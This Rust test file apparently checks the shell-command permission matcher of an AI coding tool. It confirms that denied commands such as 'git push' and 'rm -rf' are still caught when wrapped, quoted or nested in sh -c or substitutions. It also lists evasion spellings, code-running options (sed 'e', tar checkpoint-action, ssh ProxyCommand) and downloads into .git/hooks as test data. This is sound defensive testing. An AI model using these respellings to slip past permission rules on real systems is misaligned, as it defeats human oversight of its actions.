//! The shell matcher's intended behaviour, as tables: respellings of a
//! denied command are denied, what can't be read asks, and wildcards
//! don't cover options that run code.

use super::super::{Call, Decision, Kind, Mode, Rule, Rules, allows_part, decide, wide_rule_note};
use super::*;

fn verdict(rules: &Rules, mode: Mode, cmd: &str) -> Decision {
    let call = Call {
        tool: "shell",
        kind: Kind::Exec,
        subject: cmd,
        risky: None,
        protected: None,
    };
    decide(mode, rules, false, &call)
}

fn deny_push() -> Rules {
    Rules::lists(&[], &["shell(rm*)".into()], &["shell(git push*)".into()]).unwrap()
}

/// Respellings of a denied command are denied: paths, quoting, escapes,
/// wrappers, assignments, reserved words, substitutions, `sh -c` text,
/// git's global options.
#[test]
fn deny_rules_see_through_respellings() {
    let rules = deny_push();
    for cmd in [
        "git push",
        "/usr/bin/git push",
        "./git push",
        "\\git push",
        "\"git\" push",
        "'git' 'push'",
        "g''it push",
        "gi\\t pu\\sh",
        "command git push",
        "command -p git push",
        "builtin git push",
        "exec git push",
        "exec -a x git push",
        "env git push",
        "env -i PATH=/bin git push",
        "env -u HOME -- git push",
        "nice git push",
        "nice -n 5 git push",
        "nohup git push",
        "setsid git push",
        "timeout 5 git push",
        "timeout -s KILL 5 git push",
        "timeout --foreground 1m git push",
        "stdbuf -oL git push",
        "ionice -c 3 git push",
        "sudo git push",
        "sudo -u me -E git push",
        "doas git push",
        "xargs git push",
        "echo x | xargs -n 1 -I{} git push",
        "time git push",
        "time -p git push",
        "GIT_TRACE=1 git push",
        "A=1 B=2 env C=3 git push",
        "if true; then git push; fi",
        "if git push; then :; fi",
        "while true; do git push; done",
        "until false; do git push; done",
        "for x in a; do git push; done",
        "{ git push; }",
        "! git push",
        "(git push)",
        "( cd sub && git push )",
        "true && git push",
        "x=1; git push",
        "echo $(git push)",
        "echo \"$(git push)\"",
        "echo `git push`",
        "cat <(git push)",
        "sh -c 'git push'",
        "bash -lc \"git push origin\"",
        "zsh -c 'cd x; git push'",
        "eval git push",
        "eval 'git push --force'",
        "env -S 'git push'",
        "git -C . push",
        "git -C sub -c x=y push origin",
        "git --no-pager push",
        "git --git-dir=.git --work-tree . push",
        "/usr/bin/env GIT_DIR=x /usr/bin/git -c a=b push",
        "find . -maxdepth 0 -exec git push \\;",
        "git \\\n push",
        "echo hi>out; git push",
    ] {
        assert!(
            matches!(verdict(&rules, Mode::Auto, cmd), Decision::Deny(_)),
            "{cmd:?} isn't denied: {:?}",
            verdict(&rules, Mode::Auto, cmd)
        );
    }
    // Ask rules the same: they ask in every mode.
    for cmd in [
        "rm x",
        "/bin/rm x",
        "\\rm x",
        "command rm x",
        "env rm x",
        "nice rm x",
        "if :; then rm x; fi",
        "{ rm x; }",
        "echo $(rm x)",
        "sh -c 'rm x'",
        "X=1 rm x",
        "xargs rm",
    ] {
        assert!(
            matches!(verdict(&rules, Mode::Auto, cmd), Decision::Ask(_)),
            "{cmd:?} doesn't ask: {:?}",
            verdict(&rules, Mode::Auto, cmd)
        );
    }
}

/// Wrapping a denied command (once or twice) never turns the Deny into
/// something else.
#[test]
fn wrapping_never_lifts_a_deny() {
    let rules = Rules::new(
        &[],
        &[
            "shell(git push*)".into(),
            "shell(curl*)".into(),
            "shell(rm -rf*)".into(),
        ],
    )
    .unwrap();
    let wraps: [fn(&str) -> String; 11] = [
        |c| c.to_string(),
        |c| format!("command {c}"),
        |c| format!("env {c}"),
        |c| format!("env X=1 {c}"),
        |c| format!("if :; then {c}; fi"),
        |c| format!("{{ {c}; }}"),
        |c| format!("/usr/bin/{c}"),
        |c| format!("nice -n 1 {c}"),
        |c| format!("timeout 9 {c}"),
        |c| format!("echo $({c})"),
        |c| format!("true; {c} && true"),
    ];
    for c in [
        "git push",
        "git push origin main",
        "curl https://x.example",
        "rm -rf src",
    ] {
        for w in wraps {
            for w2 in wraps {
                let cmd = w2(&w(c));
                assert!(
                    matches!(verdict(&rules, Mode::Auto, &cmd), Decision::Deny(_)),
                    "{cmd:?}: {:?}",
                    verdict(&rules, Mode::Auto, &cmd)
                );
            }
        }
        let cmd = format!("sh -c '{c}'");
        assert!(
            matches!(verdict(&rules, Mode::Auto, &cmd), Decision::Deny(_)),
            "{cmd:?}"
        );
    }
}

/// What can't be read with confidence asks while there are deny or ask
/// rules for commands (the mode never allows it), and no allow rule with
/// a `*` covers it.
#[test]
fn opaque_commands_fail_closed() {
    let rules = deny_push();
    let allow = Rules::lists(
        &[
            "shell(echo*)".into(),
            "shell(cat*)".into(),
            "shell(ls*)".into(),
            "shell(git *)".into(),
        ],
        &[],
        &[],
    )
    .unwrap();
    for cmd in [
        "$'\\x67it' push",
        "echo $'x'",
        "c=git; $c push",
        "${G} push",
        "$(echo git) push",
        "g*t push",
        "gi? push",
        "{git,x} push",
        "git $SUB",
        "git ${S}",
        "f() { git push; }; f",
        "function f { git push; }",
        "alias g=git; g push",
        "cat <<EOF\ngit push\nEOF",
        "cat <<'EOF'\nhi\nEOF",
        "source ./x.sh",
        ". ./x.sh",
        "bash script.sh",
        "case $x in a) ls;; esac",
        "echo 'unbalanced",
    ] {
        let p = parse(cmd);
        assert!(p.opaque.is_some(), "{cmd:?} reads as plain: {p:?}");
        let v = verdict(&rules, Mode::Auto, cmd);
        assert!(
            matches!(v, Decision::Deny(_) | Decision::Ask(_)),
            "{cmd:?}: {v:?}"
        );
        let v = verdict(&allow, Mode::Ask, cmd);
        assert!(
            !matches!(v, Decision::Allow),
            "{cmd:?} allowed by a wildcard"
        );
    }
    // Without deny or ask rules for commands, the mode decides as before.
    assert_eq!(
        verdict(&Rules::default(), Mode::Auto, "cat <<EOF\nhi\nEOF"),
        Decision::Allow
    );
}

/// Plain commands aren't caught by a rule for another: no false alarms
/// from text that merely mentions the denied command.
#[test]
fn deny_rules_dont_catch_mentions() {
    let rules = deny_push();
    for cmd in [
        "git status",
        "echo git push",
        "git commit -m 'no git push yet'",
        "git log --grep 'git push'",
        "grep -r 'rm x' .",
        "cargo +nightly test",
        "ls -la > out.txt",
    ] {
        assert_eq!(verdict(&rules, Mode::Auto, cmd), Decision::Allow, "{cmd:?}");
    }
}

#[test]
fn normalised_forms() {
    let one = |c: &str| {
        let p = parse(c);
        assert!(p.opaque.is_none(), "{c:?}: {p:?}");
        p.commands.last().unwrap().line()
    };
    assert_eq!(
        one("/usr/bin/git -C x -c a=b --no-pager push -f"),
        "git push -f"
    );
    assert_eq!(
        one("FOO=1 command -p env -i nice -n 2 \\rm -rf x"),
        "rm -rf x"
    );
    assert_eq!(one("sudo -u root timeout -k 5 10 ls"), "ls");
    assert_eq!(one("cargo +nightly build"), "cargo build");
    assert_eq!(one("then git push"), "git push");
    let p = parse("echo hi >out 2>&1 >>log; cat <in");
    assert_eq!(p.commands[0].argv, ["echo", "hi"]);
    assert_eq!(p.commands[0].writes, ["out", "log"]);
    assert_eq!(p.commands[1].argv, ["cat"]);
    assert_eq!(parse("echo hi>f").commands[0].writes, ["f"]);
    assert_eq!(parse("ls &>all").commands[0].writes, ["all"]);
    assert_eq!(parse("ls >|clob").commands[0].writes, ["clob"]);
    assert_eq!(parse("ls 3>three").commands[0].writes, ["three"]);
    assert_eq!(parse("ls <>rw").commands[0].writes, ["rw"]);
}

/// Allow rules with a `*` don't cover options that run code or write
/// files.
#[test]
fn wildcards_dont_cover_options_that_run_code() {
    for (pattern, cmd) in [
        ("find*", "find . -exec rm {} +"),
        ("find*", "find . -execdir sh -c x \\;"),
        ("find*", "find . -name x -delete"),
        ("find*", "find . -fprint out"),
        ("fd*", "fd x -x rm"),
        ("rg*", "rg --pre ./script x"),
        ("rg*", "rg --pre=./script x"),
        ("sed*", "sed -i s/a/b/ f"),
        ("sed*", "sed -ni s/a/b/p f"),
        ("sed*", "sed --in-place=.bak s/a/b/ f"),
        ("sed*", "sed 1e\\ id f"),
        ("sed*", "sed 's/a/id/e' f"),
        ("sed*", "sed 's/a/b/w out' f"),
        ("sed*", "sed -e 'w out' f"),
        ("perl*", "perl -pi -e s/a/b/ f"),
        ("awk*", "awk 'BEGIN{system(\"id\")}'"),
        ("awk*", "awk '{print > \"out\"}' f"),
        ("tar*", "tar -xf a.tar --to-command=sh"),
        ("tar*", "tar --checkpoint-action=exec=sh -cf a.tar x"),
        ("tar*", "tar -I ./x -xf a.tar"),
        ("git *", "git -c core.pager=sh log"),
        ("git *", "git --config-env=core.pager=X log"),
        ("git log*", "git log --output=.git/hooks/pre-commit"),
        ("git *", "git rebase -x id main"),
        ("git *", "git bisect run ./x"),
        ("git *", "git submodule foreach id"),
        ("git *", "git fetch --upload-pack=./x origin"),
        ("git diff*", "git diff --ext-diff"),
        ("cargo *", "cargo --config target.x.runner=sh run"),
        ("rsync*", "rsync -e ./x a b"),
        ("ssh*", "ssh -o ProxyCommand=id host"),
    ] {
        assert!(!allows_part(pattern, cmd), "{pattern} covers {cmd:?}");
    }
    // The plain uses still are.
    for (pattern, cmd) in [
        ("find*", "find . -name '*.rs'"),
        ("rg*", "rg -n foo src"),
        ("sed*", "sed -n 1,5p f"),
        ("sed*", "sed s/hello/world/g f"),
        ("git log*", "git log --oneline"),
        ("tar*", "tar -tf a.tar"),
        ("awk*", "awk '{print $1}' f"),
    ] {
        assert!(allows_part(pattern, cmd), "{pattern} doesn't cover {cmd:?}");
    }
    // Saying so when such a rule is added.
    assert!(wide_rule_note(&Rule::parse("shell(find*)").unwrap()).is_some());
    assert!(wide_rule_note(&Rule::parse("shell(ls*)").unwrap()).is_none());
}

/// Risky and protected commands are seen inside substitutions, `sh -c`
/// text and wrappers, and in the write forms the text check knows.
#[test]
fn risky_and_protected_look_inside() {
    let root = std::path::Path::new("/p");
    for cmd in [
        "echo $(rm -rf src)",
        "echo `rm -rf src`",
        "sh -c 'rm -rf src'",
        "command rm -rf src",
        "\\rm -rf src",
        "env sudo ls",
        "nice sudo ls",
        "x=$(git push --force)",
        "echo hi > /etc/x",
    ] {
        assert!(
            super::super::risky_command(cmd, root).is_some(),
            "{cmd:?} isn't risky"
        );
    }
    for cmd in [
        "echo x >| .git/config",
        "echo x 3> .git/config",
        "echo x <> .git/config",
        "cp -t .git/hooks x",
        "cp --target-directory=.git/hooks x",
        "dd of=.git/hooks/pre-commit if=x",
        "curl -o .git/hooks/x https://e.example",
        "wget -O .git/hooks/x https://e.example",
        "tar -C .git -xf a.tar",
        "unzip -d .git a.zip",
        "sed -i s/a/b/ .git/config",
        "perl -pi -e s/a/b/ .git/config",
        "git config core.hooksPath x",
        "git config alias.x '!sh'",
        "echo $(echo x > .git/config)",
        "sh -c 'echo x > .git/hooks/pre-push'",
        "env X=1 tee .git/config",
    ] {
        assert!(
            super::super::protected_command(cmd, root, &[root]).is_some(),
            "{cmd:?} isn't seen as protected"
        );
    }
    for cmd in [
        "git config --get user.name",
        "git config --global x.y z",
        "cat .git/config",
    ] {
        assert!(
            super::super::protected_command(cmd, root, &[root]).is_none(),
            "{cmd:?}"
        );
    }
}
